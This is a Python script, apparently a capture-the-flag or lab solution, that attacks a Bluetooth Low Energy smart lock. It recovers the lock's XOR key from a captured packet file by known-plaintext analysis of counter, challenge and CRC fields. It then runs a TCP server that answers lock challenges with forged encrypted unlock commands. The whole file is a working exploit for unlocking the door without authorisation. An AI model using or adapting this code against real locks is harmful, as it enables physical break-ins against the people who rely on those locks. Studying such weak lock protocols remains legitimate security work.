"""BLE Smart lock"""

import zlib
import socket
from collections import defaultdict
from scapy.all import rdpcap
from scapy.layers.bluetooth4LE import BTLE
from scapy.layers.bluetooth import ATT_Hdr


def xor_bytes(b1: bytes, b2: bytes) -> bytes:
    """XOR two equal-length byte sequences byte-by-byte and return the resulting bytes object."""
    
    return bytes(x ^ y for x, y in zip(b1, b2))


def get_grouped_connections(pcap) -> defaultdict:
    """Group packet indices from a BLE capture by connection access address, excluding 
    advertising traffic and non-ATT packets."""
    
    group_by_acc_addr = defaultdict(list)

    for idx, pkt in enumerate(pcap):
        if not pkt.haslayer(BTLE):
            continue
        
        acc_addr = pkt[BTLE].access_addr
        
        if acc_addr != 0x8e89bed6 and pkt.haslayer(ATT_Hdr):
            group_by_acc_addr[acc_addr].append(idx)
            
    return group_by_acc_addr
        
           
def get_sessions_parameters(
    pcap, connections: defaultdict
    ) -> list:
    """Extract per-connection counter, challenge, command frame, status frame, and command handle
    from ATT packets."""
    
    sessions = []    
        
    for acc_addr in connections:
        
        counter = None
        challenge = None
        cmd_frame = None
        status_frame = None
        cmd_handle = None
        
        for idx in connections[acc_addr]:
            pkt = pcap[idx]
            
            opcode = pkt[ATT_Hdr].opcode
            payload = bytes(pkt[ATT_Hdr].payload)
            
            if(
                opcode == 0x0b
            ):
                counter = int.from_bytes(payload, "little")
            elif(
                opcode == 0x1b
                and len(payload[2:]) == 4
            ):
                challenge = payload[2:]
            elif(
                (opcode == 0x12
                or opcode == 0x52)
                and len(payload[2:]) == 11
            ):
                cmd_handle = int.from_bytes(payload[:2], "little")
                cmd_frame = payload[2:]
            elif(
                opcode == 0x1b
                and len(payload[2:]) == 11
            ):
                status_frame = payload[2:]
                
        sessions.append((counter, challenge, cmd_frame, status_frame, cmd_handle))
        
    return sessions
    

def get_key_and_verified_crc(
    sessions: list
    ) -> tuple[bytes, str]:
    """Recover the 11-byte XOR key from the first session and verify CRC-32 endianness 
    across all sessions."""
    
    # XORing anything with 0x00 leaves it unchanged
    opcode_key = sessions[0][3][0:1]

    counter_pt = sessions[0][0].to_bytes(2, "little")
    counter_key = xor_bytes(counter_pt, sessions[0][2][1:3])

    challenge_key = xor_bytes(sessions[0][1], sessions[0][2][3:7])

    plain_opcode = xor_bytes(sessions[0][2][0:1], opcode_key)
    plain_7_bytes = plain_opcode + counter_pt + sessions[0][1]
    crc_val = zlib.crc32(plain_7_bytes) & 0xFFFFFFFF

    key = None
    verified_crc_endian = None

    for crc_endian in ("little", "big"):
        crc_bytes = crc_val.to_bytes(4, crc_endian)
        crc_key = xor_bytes(sessions[0][2][7:11], crc_bytes)
        candidate_key = opcode_key + counter_key + challenge_key + crc_key

        all_valid = True
        for _, _, cmd_frame, _, _ in sessions:
            dec_cmd = xor_bytes(cmd_frame, candidate_key)
            expected_crc = (zlib.crc32(dec_cmd[:7]) & 0xFFFFFFFF).to_bytes(4, crc_endian)
            if dec_cmd[7:11] != expected_crc:
                all_valid = False
                break

        if all_valid:
            key = candidate_key
            verified_crc_endian = crc_endian
            break

    assert key is not None, "Failed to recover a valid 11-byte key"
    return key, verified_crc_endian


def get_live_parameters(
    sessions: list, key: bytes, crc_endian: str
) -> tuple[int, int, int]:
    """Validate all sessions and return (cmd_handle, unlock_opcode, start_counter)."""
    opcodes = []
    max_seen_counter = 0
    cmd_handle = sessions[0][4]

    for read_cnt, _, cmd_frame, status_frame, _ in sessions:
        dec_cmd = xor_bytes(cmd_frame, key)
        dec_status = xor_bytes(status_frame, key)

        expected_status_crc = (zlib.crc32(dec_status[:7]) & 0xFFFFFFFF).to_bytes(4, crc_endian)
        if dec_status[0] != 0x00 or dec_status[7:11] != expected_status_crc:
            raise ValueError("Status frame decryption or CRC check failed.")

        cmd_op = dec_cmd[0]
        cmd_cnt = int.from_bytes(dec_cmd[1:3], "little")

        opcodes.append(cmd_op)
        max_seen_counter = max(max_seen_counter, read_cnt, cmd_cnt)

    # Capture alternates lock/unlock and ends locked (opcodes[-1]), so pick the other opcode
    unlock_opcode = next(op for op in set(opcodes) if op != opcodes[-1])
    start_counter = max_seen_counter + 1

    return cmd_handle, unlock_opcode, start_counter



# TCP SERVER LISTENING ON 9101

def run_server():
    """Create, configure, bind, and listen on a TCP socket on port 9101."""
    
    server_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server_sock.bind(("0.0.0.0", 9101))
    server_sock.listen()
    return server_sock

def open_door(
    server_sock, key: bytes, verified_crc_endian: str, 
    start_counter: int, unlock_opcode: int, cmd_handle: int
    ) -> None:
    """Accept incoming TCP connections, parse challenges, send encrypted unlock write commands
    with incrementing counters, and verify status replies."""
    
    current_counter = start_counter

    while True:
        conn, _ = server_sock.accept()
        
        with conn, conn.makefile("r", encoding="utf-8") as reader:
            notify = reader.readline()
            print(notify.strip())
            
            if not notify:
                continue
            
            tokens = notify.strip().split()
            challenge = bytes.fromhex(tokens[2])
            
            unlock_plain_frame = bytes([unlock_opcode]) + current_counter.to_bytes(2, "little") + challenge

            crc_frame = (zlib.crc32(unlock_plain_frame) & 0xFFFFFFFF).to_bytes(4, verified_crc_endian)
            
            unlock_encr_frame = xor_bytes(unlock_plain_frame + crc_frame, key)
            
            transmit_msg = f"WRITE {hex(cmd_handle)} {unlock_encr_frame.hex()}\n"
            conn.sendall(transmit_msg.encode("utf-8"))
            current_counter += 2
            
            notify = reader.readline()
            print(notify.strip())
            
            if not notify:
                continue
                
            tokens = notify.strip().split()
            status_frame = bytes.fromhex(tokens[2])
            
            accept_check = xor_bytes(status_frame, key)[0]
            if accept_check == 0:
                print("Accepted and unlocked!")
                

def main():
    pcap = rdpcap("capture-5.pcap")
    connections = get_grouped_connections(pcap)
    
    sessions = get_sessions_parameters(pcap, connections)
    
    key, verified_crc_endian = get_key_and_verified_crc(sessions)
    
    cmd_handle, unlock_opcode, start_counter = get_live_parameters(
    sessions, key, verified_crc_endian)
    
    server_sock = run_server()
    open_door(server_sock, key, verified_crc_endian, start_counter, unlock_opcode, cmd_handle)
    
    
if __name__ == "__main__":
    main()